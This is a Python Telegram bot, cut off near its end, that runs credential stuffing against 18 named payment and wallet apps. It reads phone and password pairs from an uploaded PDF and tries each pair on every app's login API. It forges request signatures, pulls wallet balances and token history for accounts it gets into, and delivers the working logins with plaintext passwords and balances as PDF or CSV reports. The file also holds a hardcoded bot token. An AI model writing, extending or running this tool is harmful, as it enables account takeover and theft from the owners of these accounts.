import io
import re
import json
import csv
import sqlite3
import asyncio
import hashlib
import traceback
import os
from datetime import datetime
from pathlib import Path
import urllib.parse
import PyPDF2
import aiohttp
from reportlab.lib.pagesizes import A4
from reportlab.platypus import SimpleDocTemplate, Table, TableStyle
from reportlab.lib import colors
from reportlab.lib.units import inch
from telegram import Update, ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardRemove
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, ConversationHandler, CallbackQueryHandler

# ==================== CONFIGURATION ====================
BOT_TOKEN = "8669132352:AAFPQ5oF86ibTInDdZp5PWLYO3F3_Z9QjSY"
OWNER_ID = 8351204457
AUTHORIZED_USERS = None

# File to store custom APIs
CUSTOM_APIS_FILE = "custom_apis.json"

WAITING_FOR_API_SELECTION = 0
WAITING_FOR_CUSTOM_API = 1
WAITING_FOR_PDF = 2
WAITING_FOR_DELAY = 3
WAITING_FOR_ADD_API = 4
WAITING_FOR_EDIT_API_SELECT = 5
WAITING_FOR_EDIT_API_DATA = 6

user_data_store = {}
user_tasks = {}

# Fixed delay between numbers (seconds)
FIXED_DELAY = 3

# ==================== DEFAULT APIs ====================
DEFAULT_APIS = {
    "penguinpay": {
        "name": "PenguinPay",
        "login_url": "https://api.penguinpay-app.com/app/auth/login",
        "wallet_url": "https://api.penguinpay-app.com/app/user/account/wallet",
        "token_history_url": "https://api.penguinpay-app.com/app/user/token/history",
        "origin": "https://app-web.penguinpay-app.com",
        "referer": "https://app-web.penguinpay-app.com/",
    },
    "showpay": {
        "name": "ShowPay",
        "login_url": "https://api.showpay-web.com/app/auth/login",
        "wallet_url": "https://api.showpay-web.com/app/user/account/wallet",
        "token_history_url": "https://api.showpay-web.com/app/user/token/history",
        "origin": "https://app-web.showpay-web.com",
        "referer": "https://app-web.showpay-web.com/",
    },
    "atg": {
        "name": "ATG",
        "login_url": "https://api.atg-game.com/app/auth/login",
        "wallet_url": "https://api.atg-game.com/app/user/account/wallet",
        "token_history_url": "https://api.atg-game.com/app/user/token/history",
        "origin": "https://app-web.atg-game.com",
        "referer": "https://app-web.atg-game.com",
    },
    "rs": {
        "name": "RS",
        "login_url": "https://api.rswallet-api.com/app/auth/login",
        "wallet_url": "https://api.rswallet-api.com/app/user/account/wallet",
        "token_history_url": "https://api.rswallet-api.com/app/user/token/history",
        "origin": "https://app-web.rswallet-api.com",
        "referer": "https://app-web.rswallet-api.com",
    },
    "swift": {
        "name": "Swift",
        "login_url": "https://api-v2.swiftpay-app.com/app/auth/login",
        "wallet_url": "https://api-v2.swiftpay-app.com/app/user/account/wallet",
        "token_history_url": "https://api-v2.swiftpay-app.com/app/user/token/history",
        "origin": "https://app-web.swiftpay-app.com",
        "referer": "https://app-web.swiftpay-app.com",
    },
    "miller": {
        "name": "Miller",
        "login_url": "https://api.millerpay-app.com/app/auth/login",
        "wallet_url": "https://api.millerpay-app.com/app/user/account/wallet",
        "token_history_url": "https://api.millerpay-app.com/app/user/token/history",
        "origin": "https://app-web.millerpay-app.com",
        "referer": "https://app-web.millerpay-app.com",
    },
    "top": {
        "name": "Top",
        "login_url": "https://api.toppay-web.com/app/auth/login",
        "wallet_url": "https://api.toppay-web.com/app/user/account/wallet",
        "token_history_url": "https://api.toppay-web.com/app/user/token/history",
        "origin": "https://app.toppay-web.com",
        "referer": "https://app.toppay-web.com/",
    },
    "smart": {
        "name": "Smart",
        "login_url": "https://api.smartwallet-app.com/app/auth/login",
        "wallet_url": "https://api.smartwallet-app.com/app/user/account",
        "token_history_url": "https://api.smartwallet-app.com/app/user/token/history",
        "origin": "https://app-web.smartwallet-app.com",
        "referer": "https://app-web.smartwallet-app.com",
    },
    "east": {
        "name": "East",
        "login_url": "https://api.eastpay-wallet.com/app/auth/login",
        "wallet_url": "https://api.eastpay-wallet.com/app/user/account/wallet",
        "token_history_url": "https://api.eastpay-wallet.com/app/user/token/history",
        "origin": "https://app-web.eastpay-wallet.com",
        "referer": "https://app-web.eastpay-wallet.com",
    },
    "paysetu": {
        "name": "Paysetu",
        "login_url": "https://api.paysetu-app.com/app/auth/login",
        "wallet_url": "https://api.paysetu-app.com/app/user/account/wallet",
        "token_history_url": "https://api.paysetu-app.com/app/user/token/history",
        "origin": "https://app-web.paysetu-app.com",
        "referer": "https://app-web.paysetu-app.com/login",
    },
    "autumn": {
        "name": "Autumn",
        "login_url": "https://api.masalape.com/app/auth/login",
        "wallet_url": "https://api.masalape.com/app/user/account/wallet",
        "token_history_url": "https://api.masalape.com/app/user/token/history",
        "origin": "https://app-web.autumnpe.com",
        "referer": "https://app-web.autumnpe.com/login?code=farnmoneyn5t",
    },
    "da7": {
        "name": "DA7",
        "login_url": "https://api.da7pay-api.com/app/auth/login",
        "wallet_url": "https://api.da7pay-api.com/app/user/account/wallet",
        "token_history_url": "https://api.da7pay-api.com/app/user/token/history",
        "origin": "https://app-web.da7pay.com",
        "referer": "https://app-web.da7pay.com/login",
    },
    "mobius": {
        "name": "Mobius",
        "login_url": "https://api.mobiuspe-app.com/app/auth/login",
        "wallet_url": "https://api.mobiuspe-app.com/app/user/account/wallet",
        "token_history_url": "https://api.mobiuspe-app.com/app/user/token/history",
        "origin": "https://app-web.mobiuspe-app.com",
        "referer": "https://app-web.mobiuspe-app.com/login?code=earnmoney4gb",
    },
    "tata": {
        "name": "Tata",
        "login_url": "https://api.tatapay-web.com/app/auth/login",
        "wallet_url": "https://api.tatapay-web.com/app/user/account/wallet",
        "token_history_url": "https://api.tatapay-web.com/app/user/token/history",
        "origin": "https://app-web.tatapay-web.com",
        "referer": "https://app-web.tatapay-web.com/login?code=0dashowpa4ry",
    },
    "o": {
        "name": "O",
        "login_url": "https://api.opay-app.com/app/auth/login",
        "wallet_url": "https://api.opay-app.com/app/user/account/wallet",
        "token_history_url": "https://api.opay-app.com/app/user/token/history",
        "origin": "https://app-web.opay-app.com",
        "referer": "https://app-web.opay-app.com/login",
    },
    "shark": {
        "name": "Shark",
        "login_url": "https://api.sharkpay-app.com/app/auth/login",
        "wallet_url": "https://api.sharkpay-app.com/app/user/account/wallet",
        "token_history_url": "https://api.sharkpay-app.com/app/user/token/history",
        "origin": "https://app-web.sharkpay-app.com",
        "referer": "https://app-web.sharkpay-app.com/login",
    },
    "ola": {
        "name": "Ola",
        "login_url": "https://api.app-olapay.com/app/auth/login",
        "wallet_url": "https://api.app-olapay.com/app/user/account/wallet",
        "token_history_url": "https://api.app-olapay.com/app/user/token/history",
        "origin": "https://app-web.app-olapay.com",
        "referer": "https://app-web.app-olapay.com/login",
    },
    "hoyo": {
        "name": "Hoyo",
        "login_url": "https://api.hoyopay-app.com/app/auth/login",
        "wallet_url": "https://api.hoyopay-app.com/app/user/account/wallet",
        "token_history_url": "https://api.hoyopay-app.com/app/user/token/history",
        "origin": "https://app-web.hoyopay-app.com",
        "referer": "https://app-web.hoyopay-app.com/login",
    },
}

# ==================== LOAD/SAVE CUSTOM APIs ====================
def load_custom_apis():
    if os.path.exists(CUSTOM_APIS_FILE):
        try:
            with open(CUSTOM_APIS_FILE, "r") as f:
                return json.load(f)
        except:
            return {}
    return {}

def save_custom_apis(custom_apis):
    with open(CUSTOM_APIS_FILE, "w") as f:
        json.dump(custom_apis, f, indent=2)

def get_all_apis():
    apis = dict(DEFAULT_APIS)
    custom = load_custom_apis()
    # Ensure custom APIs have token_history_url
    for key, api in custom.items():
        if "token_history_url" not in api:
            # Auto-generate from login_url
            api["token_history_url"] = api["login_url"].replace("/auth/login", "/user/token/history")
    apis.update(custom)
    return apis

# ==================== DATABASE ====================
def init_database():
    conn = sqlite3.connect("bot_database.db")
    c = conn.cursor()
    c.execute("CREATE TABLE IF NOT EXISTS chat_history (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, first_name TEXT, last_name TEXT, message_type TEXT, message_content TEXT, file_name TEXT, api_url TEXT, api_name TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
    c.execute("CREATE TABLE IF NOT EXISTS reports (id INTEGER PRIMARY KEY AUTOINCREMENT, requested_by INTEGER, api_url TEXT, api_name TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP, total_tested INTEGER, successful_logins INTEGER, report_json TEXT, report_csv TEXT, report_pdf BLOB)")
    c.execute("CREATE TABLE IF NOT EXISTS api_history (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, api_name TEXT, api_url TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
    c.execute("CREATE TABLE IF NOT EXISTS checkpoints (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, api_key TEXT, api_name TEXT, last_index INTEGER, total INTEGER, hits INTEGER, status TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
    # NEW: hits table with last_date column
    c.execute("CREATE TABLE IF NOT EXISTS hits (id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, api_key TEXT, api_name TEXT, phone TEXT, password TEXT, balance TEXT, last_date TEXT, user_id_val TEXT, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
    conn.commit()
    conn.close()
    print("Database initialized")

def save_checkpoint(user_id, api_key, api_name, last_index, total, hits, status):
    try:
        conn = sqlite3.connect("bot_database.db")
        conn.execute("DELETE FROM checkpoints WHERE user_id=? AND api_key=?", (user_id, api_key))
        conn.execute("INSERT INTO checkpoints (user_id, api_key, api_name, last_index, total, hits, status) VALUES (?,?,?,?,?,?,?)",
                     (user_id, api_key, api_name, last_index, total, hits, status))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"Checkpoint save error: {e}")

def save_hit(user_id, api_key, api_name, phone, password, balance, last_date, user_id_val):
    try:
        conn = sqlite3.connect("bot_database.db")
        conn.execute("INSERT INTO hits (user_id, api_key, api_name, phone, password, balance, last_date, user_id_val) VALUES (?,?,?,?,?,?,?,?)",
                     (user_id, api_key, api_name, phone, password, balance, last_date, user_id_val))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"Hit save error: {e}")

def get_hits_for_api(user_id, api_key):
    try:
        conn = sqlite3.connect("bot_database.db")
        c = conn.cursor()
        c.execute("SELECT phone, password, balance, last_date, user_id_val FROM hits WHERE user_id=? AND api_key=?", (user_id, api_key))
        rows = c.fetchall()
        conn.close()
        return [{"phone": r[0], "password": r[1], "balance": r[2], "last_date": r[3], "user_id": r[4]} for r in rows]
    except:
        return []

def clear_hits(user_id, api_key=None):
    try:
        conn = sqlite3.connect("bot_database.db")
        if api_key:
            conn.execute("DELETE FROM hits WHERE user_id=? AND api_key=?", (user_id, api_key))
        else:
            conn.execute("DELETE FROM hits WHERE user_id=?", (user_id,))
        conn.execute("DELETE FROM checkpoints WHERE user_id=?", (user_id,))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"Clear hits error: {e}")

def save_chat_history(user_id, username, first_name, last_name, message_type, message_content="", file_name="", api_url="", api_name=""):
    try:
        conn = sqlite3.connect("bot_database.db")
        conn.execute("INSERT INTO chat_history (user_id,username,first_name,last_name,message_type,message_content,file_name,api_url,api_name) VALUES (?,?,?,?,?,?,?,?,?)", (user_id, username, first_name, last_name, message_type, message_content, file_name, api_url, api_name))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"DB error: {e}")

# ==================== HELPERS ====================
def clean_string(text):
    if not text:
        return text
    text = str(text).strip()
    if text.startswith("'"):
        text = text[1:]
    if text.endswith("'"):
        text = text[:-1]
    return text.strip()

def clean_phone(phone_str):
    phone_str = clean_string(phone_str)
    digits = re.sub(r"\D", "", str(phone_str))
    if len(digits) == 12 and digits.startswith("91"):
        return digits[2:]
    if len(digits) == 10:
        return digits
    if len(digits) > 10:
        return digits[-10:]
    return None

def clean_password(password_str):
    return clean_string(password_str)

def extract_credentials_from_pdf(pdf_bytes):
    credentials = []
    current_phone = None
    current_password = None
    pdf_file = io.BytesIO(pdf_bytes)
    reader = PyPDF2.PdfReader(pdf_file)
    for page in reader.pages:
        text = page.extract_text()
        if not text:
            continue
        for line in text.split("\n"):
            line = clean_string(line.strip())
            if not line:
                continue
            numbers = re.findall(r"\b\d{10}\b", line)
            if numbers:
                for num in numbers:
                    cleaned = clean_phone(num)
                    if cleaned:
                        if current_phone and current_password:
                            credentials.append({"phone": current_phone, "password": current_password})
                        current_phone = cleaned
                        current_password = None
                        remaining = re.sub(r"\b\d{10}\b", "", line).strip()
                        if remaining:
                            current_password = clean_password(remaining)
            else:
                cleaned_line = clean_password(line)
                if current_phone and not current_password:
                    current_password = cleaned_line
                elif current_phone and current_password:
                    credentials.append({"phone": current_phone, "password": current_password})
                    current_phone = None
                    current_password = None
        if current_phone and current_password:
            credentials.append({"phone": current_phone, "password": current_password})
            current_phone = None
            current_password = None
    return credentials

# ==================== TOKEN EXTRACTION ====================
def extract_session_key(result):
    if result.get("data") and isinstance(result["data"], dict):
        if result["data"].get("sessionKey"):
            return result["data"]["sessionKey"]
    if result.get("sessionKey"):
        return result.get("sessionKey")
    return None

def extract_login_token(result):
    if result.get("data") and isinstance(result["data"], dict):
        if result["data"].get("loginToken"):
            return result["data"]["loginToken"]
    if result.get("loginToken"):
        return result.get("loginToken")
    return None

def extract_user_id(result):
    if result.get("data") and isinstance(result["data"], dict):
        if result["data"].get("userId"):
            return result["data"]["userId"]
    if result.get("userId"):
        return result.get("userId")
    return None

# ==================== SIGNATURE GENERATION ====================
def generate_signature(data, session_key):
    try:
        if isinstance(data, dict):
            sorted_items = sorted(data.items())
            query_string = "&".join([f"{k}={v}" for k, v in sorted_items])
        else:
            query_string = str(data) if data else ""
        string_to_sign = f"{query_string}&{session_key}"
        return hashlib.md5(string_to_sign.encode()).hexdigest()
    except:
        return None

# ==================== TOKEN HISTORY FETCH ====================
async def fetch_token_history(session, token_history_url, session_key, user_id_val, origin, referer):
    """Fetch token history date - with page and size params."""
    try:
        print(f"   [TOKEN HISTORY] URL: {token_history_url}")
        history_data = {
            "page": 1,
            "size": 10,
            "ts": int(datetime.now().timestamp() * 1000)
        }
        if user_id_val:
            history_data["userId"] = int(user_id_val) if str(user_id_val).isdigit() else user_id_val

        print(f"   [TOKEN HISTORY] Request data: {history_data}")
        signature = generate_signature(history_data, session_key)
        print(f"   [TOKEN HISTORY] Signature: {signature}")

        history_headers = {
            "accept": "application/json, text/plain, */*",
            "content-type": "application/json;charset=UTF-8",
            "origin": origin,
            "referer": referer,
            "signature": signature,
            "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
        }

        print(f"   [TOKEN HISTORY] Making POST request...")
        timeout = aiohttp.ClientTimeout(total=15)
        async with session.post(token_history_url, json=history_data, headers=history_headers, timeout=timeout) as resp:
            text = await resp.text()
            print(f"   [TOKEN HISTORY] HTTP Status: {resp.status}")
            print(f"   [TOKEN HISTORY] Raw response: {text[:1000]}")

            try:
                result = json.loads(text)
                print(f"   [TOKEN HISTORY] Parsed JSON keys: {list(result.keys())}")

                # Try different possible paths for the date
                # Path 1: data.list[0].date (standard format)
                data_section = result.get("data", {})
                if isinstance(data_section, dict):
                    history_list = data_section.get("list", [])
                    if isinstance(history_list, list) and len(history_list) > 0:
                        first_entry = history_list[0]
                        if isinstance(first_entry, dict):
                            latest_date = first_entry.get("date", "")
                            if latest_date:
                                print(f"   [TOKEN HISTORY] DATE FOUND (path 1): {latest_date}")
                                return latest_date

                # Path 2: list[0].date (alternate format)
                history_list = result.get("list", [])
                if isinstance(history_list, list) and len(history_list) > 0:
                    first_entry = history_list[0]
                    if isinstance(first_entry, dict):
                        latest_date = first_entry.get("date", "")
                        if latest_date:
                            print(f"   [TOKEN HISTORY] DATE FOUND (path 2): {latest_date}")
                            return latest_date

                # Path 3: data[0].date (array directly in data)
                if isinstance(data_section, list) and len(data_section) > 0:
                    first_entry = data_section[0]
                    if isinstance(first_entry, dict):
                        latest_date = first_entry.get("date", "")
                        if latest_date:
                            print(f"   [TOKEN HISTORY] DATE FOUND (path 3): {latest_date}")
                            return latest_date

                # Path 4: result[0].date (array at root)
                if isinstance(result, list) and len(result) > 0:
                    first_entry = result[0]
                    if isinstance(first_entry, dict):
                        latest_date = first_entry.get("date", "")
                        if latest_date:
                            print(f"   [TOKEN HISTORY] DATE FOUND (path 4): {latest_date}")
                            return latest_date

                # Path 5: Search recursively for any "date" field
                def find_date_in_dict(d, depth=0):
                    if depth > 5:
                        return None
                    if isinstance(d, dict):
                        if "date" in d and "list" in str(d):
                            return d.get("date")
                        for v in d.values():
                            found = find_date_in_dict(v, depth + 1)
                            if found:
                                return found
                    elif isinstance(d, list):
                        for item in d:
                            found = find_date_in_dict(item, depth + 1)
                            if found:
                                return found
                    return None

                found_date = find_date_in_dict(result)
                if found_date:
                    print(f"   [TOKEN HISTORY] DATE FOUND (path 5): {found_date}")
                    return found_date

                print(f"   [TOKEN HISTORY] No date found in response")
                return None

            except Exception as e:
                print(f"   [TOKEN HISTORY] Parse error: {e}")
                print(f"   [TOKEN HISTORY] Raw text: {text}")
                return None
    except Exception as e:
        print(f"   [TOKEN HISTORY] Request error: {e}")
        traceback.print_exc()
        return None

# ==================== SINGLE API LOGIN + WALLET + TOKEN HISTORY ====================
async def login_and_check_wallet(session, api_url, wallet_url, token_history_url, phone, password, origin, referer):
    print(f"\n{'='*60}")
    print(f"LOGIN: {phone}")
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "content-type": "application/json;charset=UTF-8",
        "origin": origin,
        "referer": referer,
        "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
    }
    request_body = {"phone": phone, "password": password}
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with session.post(api_url, json=request_body, headers=headers, timeout=timeout) as resp:
            text = await resp.text()
            try:
                result = json.loads(text)
                print(f"   Login response code: {result.get('code')}")
                if resp.status == 200 and result.get("code") == 200:
                    session_key = extract_session_key(result)
                    user_id_val = extract_user_id(result)
                    login_token = extract_login_token(result)
                    print(f"   LOGIN SUCCESS! session_key present: {session_key is not None}, user_id: {user_id_val}")
                    if not session_key:
                        session_key = login_token
                    balance = 0
                    token_history_date = None

                    # Fetch wallet balance
                    if session_key and wallet_url:
                        print(f"   Fetching wallet balance...")
                        wallet_data = {"ts": int(datetime.now().timestamp() * 1000)}
                        if user_id_val:
                            wallet_data["userId"] = int(user_id_val) if str(user_id_val).isdigit() else user_id_val
                        signature = generate_signature(wallet_data, session_key)
                        wallet_headers = {
                            "accept": "application/json, text/plain, */*",
                            "content-type": "application/json;charset=UTF-8",
                            "origin": origin,
                            "referer": referer,
                            "signature": signature,
                            "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
                        }
                        async with session.post(wallet_url, json=wallet_data, headers=wallet_headers, timeout=timeout) as wresp:
                            wtext = await wresp.text()
                            try:
                                wresult = json.loads(wtext)
                                print(f"   Wallet code: {wresult.get('code')}")
                                if wresp.status == 200 and wresult.get("code") == 200:
                                    data = wresult.get("data", {})
                                    if "xtoken" in data:
                                        balance = float(data["xtoken"])
                                        print(f"   XTOKEN BALANCE: {balance}")
                                    else:
                                        balance = 0
                                        print(f"   No xtoken, balance: 0")
                                else:
                                    print(f"   Wallet API error: {wresult.get('message', 'Unknown')}")
                            except Exception as e:
                                print(f"   Wallet parse error: {e}")
                                balance = 0

                    # Fetch token history date
                    if session_key and token_history_url:
                        print(f"   Fetching token history...")
                        token_history_date = await fetch_token_history(session, token_history_url, session_key, user_id_val, origin, referer)

                    print(f"   Final -> Balance: {balance}, Token Date: {token_history_date}")

                    # Skip if balance=0 AND no token history date
                    if balance == 0 and not token_history_date:
                        print(f"   SKIPPED: Balance=0 and No Token History")
                        return False, None, None, None

                    return True, balance, user_id_val, token_history_date
                else:
                    print(f"   LOGIN FAILED: {result.get('message', 'Failed')}")
                    return False, None, None, None
            except json.JSONDecodeError as e:
                print(f"   JSON decode error: {e}, text: {text[:200]}")
                return False, None, None, None
    except Exception as e:
        print(f"   Request error: {e}")
        return False, None, None, None

# ==================== INDEPENDENT API RUNNER ====================
async def run_single_api_independently(session, api_key, api_info, credentials, update, context, user_id, apis_dict):
    """Run one API independently across all credentials like a standalone bot"""
    api_name = api_info["name"]
    successful_accounts = []
    checked = 0
    total = len(credentials)
    cancelled = False
    last_progress_edit = 0
    progress_msg_id = None
    progress_chat_id = None

    # Get token_history_url from api_info (may be None for very old custom APIs)
    token_history_url = api_info.get("token_history_url")

    print("\n🚀 [" + api_name + "] Starting independent check...")
    if token_history_url:
        print("   [" + api_name + "] Token History URL: " + token_history_url)
    else:
        print("   [" + api_name + "] No Token History URL configured")

    try:
        for i, cred in enumerate(credentials, 1):
            task = user_tasks.get(user_id)
            if task and task.done():
                print("   [" + api_name + "] Cancelled by user at " + str(i) + "/" + str(total))
                cancelled = True
                break

            phone = cred.get("phone")
            password = cred.get("password")
            if not phone or not password:
                continue

            checked = i

            try:
                success, balance, user_id_val, token_history_date = await login_and_check_wallet(
                    session,
                    api_info["login_url"],
                    api_info["wallet_url"],
                    token_history_url,
                    phone,
                    password,
                    api_info["origin"],
                    api_info["referer"]
                )
            except asyncio.CancelledError:
                print("   [" + api_name + "] Cancelled at " + str(i) + "/" + str(total))
                cancelled = True
                break
            except Exception as e:
                success, balance, user_id_val, token_history_date = False, None, None, None

            if success:
                bal_str = "{:.2f}".format(balance) if balance is not None else "0.00"
                last_date = token_history_date or "N/A"
                successful_accounts.append({
                    "phone": phone,
                    "password": password,
                    "balance": bal_str,
                    "last_date": last_date,
                    "user_id": user_id_val or "N/A"
                })
                # Save hit to DB immediately with last_date
                save_hit(user_id, api_key, api_name, phone, password, bal_str, last_date, user_id_val or "N/A")

            # Update shared progress every 50 IDs
            now = datetime.now()
            should_update = (i % 50 == 0) or (i == total)
            time_since_edit = (now - datetime.fromtimestamp(last_progress_edit)).total_seconds() if last_progress_edit else 999
            should_update = should_update or (time_since_edit > 300)

            if should_update:
                print("   [" + api_name + "] Progress: " + str(i) + "/" + str(total) + " | Hits: " + str(len(successful_accounts)))
                try:
                    current_time = now.strftime("%I:%M:%S %p")
                    progress_data = user_data_store.get(user_id, {}).get("api_progress", {})
                    if api_key in progress_data:
                        progress_data[api_key]["done"] = i
                        progress_data[api_key]["hits"] = len(successful_accounts)
                        progress_data[api_key]["status"] = "✅" if i >= total else "⏳"
                        progress_data[api_key]["last_update"] = current_time

                    progress_lines = ["📊 *Overall Progress*\n━━━━━━━━━━━━━━━━━━━━"]
                    for ak, data in progress_data.items():
                        api_n = apis_dict.get(ak, {}).get("name", ak)
                        bar_done = int((data["done"] / data["total"]) * 10) if data["total"] > 0 else 0
                        bar = "█" * bar_done + "░" * (10 - bar_done)
                        last_up = data.get("last_update", "--:--:-- --")
                        progress_lines.append(data["status"] + " " + api_n + " [" + last_up + "]: " + str(data["done"]) + "/" + str(data["total"]) + " " + bar + " 🟢" + str(data["hits"]))

                    progress_text = "\n".join(progress_lines)

                    msg_id = user_data_store.get(user_id, {}).get("progress_msg_id")
                    chat_id = user_data_store.get(user_id, {}).get("progress_chat_id")
                    if msg_id and chat_id:
                        msg_age = (now - datetime.fromtimestamp(last_progress_edit)).total_seconds() if last_progress_edit else 0
                        if msg_age > 1800 and last_progress_edit > 0:
                            new_msg = await context.bot.send_message(
                                chat_id=chat_id,
                                text=progress_text,
                                parse_mode="Markdown"
                            )
                            user_data_store[user_id]["progress_msg_id"] = new_msg.message_id
                            try:
                                await context.bot.delete_message(chat_id=chat_id, message_id=msg_id)
                            except:
                                pass
                        else:
                            await context.bot.edit_message_text(
                                chat_id=chat_id,
                                message_id=msg_id,
                                text=progress_text,
                                parse_mode="Markdown"
                            )
                        last_progress_edit = now.timestamp()
                except Exception as e:
                    print("   [" + api_name + "] Progress update error: " + str(e))
                    last_progress_edit = 0

            if i < total:
                await asyncio.sleep(FIXED_DELAY)

    except asyncio.CancelledError:
        print("   [" + api_name + "] Task cancelled externally")
        cancelled = True
    except Exception as e:
        print("   [" + api_name + "] CRASHED: " + str(e))
        traceback.print_exc()

    # Reload hits from DB
    db_hits = get_hits_for_api(user_id, api_key)
    if db_hits:
        existing_phones = {s["phone"] for s in successful_accounts}
        for h in db_hits:
            if h["phone"] not in existing_phones:
                successful_accounts.append(h)

    print("   [" + api_name + "] COMPLETE! Hits: " + str(len(successful_accounts)) + "/" + str(checked))

    if successful_accounts:
        try:
            import random
            stagger_delay = random.uniform(0, 8)
            print("   [" + api_name + "] Waiting " + "{:.1f}".format(stagger_delay) + "s before sending PDF...")
            await asyncio.sleep(stagger_delay)

            pdf_bytes, filename = generate_api_pdf(successful_accounts, api_name)
            total_balance = sum(float(s.get("balance", 0)) for s in successful_accounts)
            status_text = "(Stopped!)" if cancelled else "(Done!)"
            await update.message.reply_document(
                document=io.BytesIO(pdf_bytes),
                filename=filename,
                caption="📁 *" + api_name + "* — " + str(len(successful_accounts)) + " accounts " + status_text + "\n💰 Total Balance: *" + "{:.2f}".format(total_balance) + "*"
            )
            print("   [" + api_name + "] PDF sent! Balance: " + "{:.2f}".format(total_balance))
        except Exception as e:
            print("   [" + api_name + "] Error sending PDF: " + str(e))
            traceback.print_exc()
            try:
                csv_content = "Phone,Password,Balance,Last Date,UserID\n"
                for s in successful_accounts:
                    csv_content += f"{s['phone']},{s['password']},{s.get('balance','0')},{s.get('last_date','N/A')},{s.get('user_id','N/A')}\n"
                await update.message.reply_document(
                    document=io.BytesIO(csv_content.encode()),
                    filename=f"{api_name}_backup.csv",
                    caption="📁 *" + api_name + "* — " + str(len(successful_accounts)) + " accounts (CSV backup)"
                )
                print("   [" + api_name + "] CSV backup sent!")
            except Exception as e2:
                print("   [" + api_name + "] CSV backup also failed: " + str(e2))

    save_checkpoint(user_id, api_key, api_name, checked, total, len(successful_accounts), "done" if not cancelled else "cancelled")

    return api_key, api_name, successful_accounts, checked


def generate_api_pdf(successful_accounts, api_name):
    """Generate PDF report for ONE API with Balance + Last Date columns"""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    pdf_buf = io.BytesIO()
    doc = SimpleDocTemplate(pdf_buf, pagesize=A4)

    elements = []
    chunk_size = 500
    total_hits = len(successful_accounts)

    for chunk_start in range(0, total_hits, chunk_size):
        chunk = successful_accounts[chunk_start:chunk_start + chunk_size]
        # NEW: Added "Last Date" column
        data = [["Phone Number", "Password", "Balance", "Last Date", "User ID"]]
        for s in chunk:
            data.append([s["phone"], s["password"], s.get("balance", "0"), s.get("last_date", "N/A"), s.get("user_id", "N/A")])

        # Adjusted column widths for 5 columns
        table = Table(data, colWidths=[1.5*inch, 1.3*inch, 1.0*inch, 1.3*inch, 0.9*inch], repeatRows=1)
        table.setStyle(TableStyle([
            ("BACKGROUND", (0,0), (-1,0), colors.grey),
            ("TEXTCOLOR", (0,0), (-1,0), colors.whitesmoke),
            ("ALIGN", (0,0), (-1,-1), "CENTER"),
            ("FONTNAME", (0,0), (-1,0), "Helvetica-Bold"),
            ("BACKGROUND", (0,1), (-1,-1), colors.beige),
            ("GRID", (0,0), (-1,-1), 0.5, colors.black),
            ("FONTSIZE", (0,0), (-1,-1), 8),
            ("TOPPADDING", (0,0), (-1,-1), 3),
            ("BOTTOMPADDING", (0,0), (-1,-1), 3),
        ]))
        elements.append(table)
        if chunk_start + chunk_size < total_hits:
            from reportlab.platypus import PageBreak
            elements.append(PageBreak())

    doc.build(elements)
    return pdf_buf.getvalue(), f"{api_name}_success_{timestamp}.pdf"

# ==================== MAIN CHECKING TASK (INDEPENDENT APIs) ====================
async def run_all_apis_checking(update, context, user_id, credentials, apis_dict):
    """Run each API as an independent task like 18 separate bots"""
    total = len(credentials)
    all_api_results = {api_key: [] for api_key in apis_dict}
    stopped_by_user = False

    clear_hits(user_id)

    print("\n" + "#"*60)
    print("STARTING INDEPENDENT API CHECK")
    print("   User: " + str(update.effective_user.first_name))
    print("   Total APIs: " + str(len(apis_dict)))
    print("   Total Accounts: " + str(total))
    print("   Fixed Delay: " + str(FIXED_DELAY) + "s between numbers (per API)")
    print("   Mode: Each API runs independently like a separate bot!")
    print("   NEW: Token History + Balance fetching enabled!")
    print("#"*60)

    progress_msg = await update.message.reply_text(
        "⏳ *Starting " + str(len(apis_dict)) + " APIs...*",
        parse_mode="Markdown"
    )
    user_data_store[user_id]["progress_msg_id"] = progress_msg.message_id
    user_data_store[user_id]["progress_chat_id"] = progress_msg.chat_id
    user_data_store[user_id]["api_progress"] = {k: {"done": 0, "total": total, "hits": 0, "status": "⏳", "last_update": datetime.now().strftime("%I:%M:%S %p")} for k in apis_dict}

    try:
        timeout = aiohttp.ClientTimeout(total=30, connect=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            tasks = []
            for api_key, api_info in apis_dict.items():
                task = asyncio.create_task(
                    run_single_api_independently(
                        session, api_key, api_info, credentials, update, context, user_id, apis_dict
                    )
                )
                tasks.append(task)

            results = await asyncio.gather(*tasks, return_exceptions=True)

            total_pdfs_sent = 0
            api_summary_lines = []

            for result in results:
                if isinstance(result, Exception):
                    print("   API task failed: " + str(result))
                    continue
                api_key, api_name, successful_accounts, checked_count = result
                all_api_results[api_key] = successful_accounts

                if successful_accounts:
                    total_balance = sum(float(s.get("balance", 0)) for s in successful_accounts)
                    api_summary_lines.append("• *" + api_name + "* — " + str(len(successful_accounts)) + "s , 💰 " + "{:.2f}".format(total_balance))
                    total_pdfs_sent += 1

    except asyncio.CancelledError:
        print("\nPROCESS CANCELLED BY USER")
        stopped_by_user = True

    # Final summary
    total_all_successes = sum(len(v) for v in all_api_results.values())

    if total_all_successes > 0:
        summary = (
            "🎉 *Done!*\n"
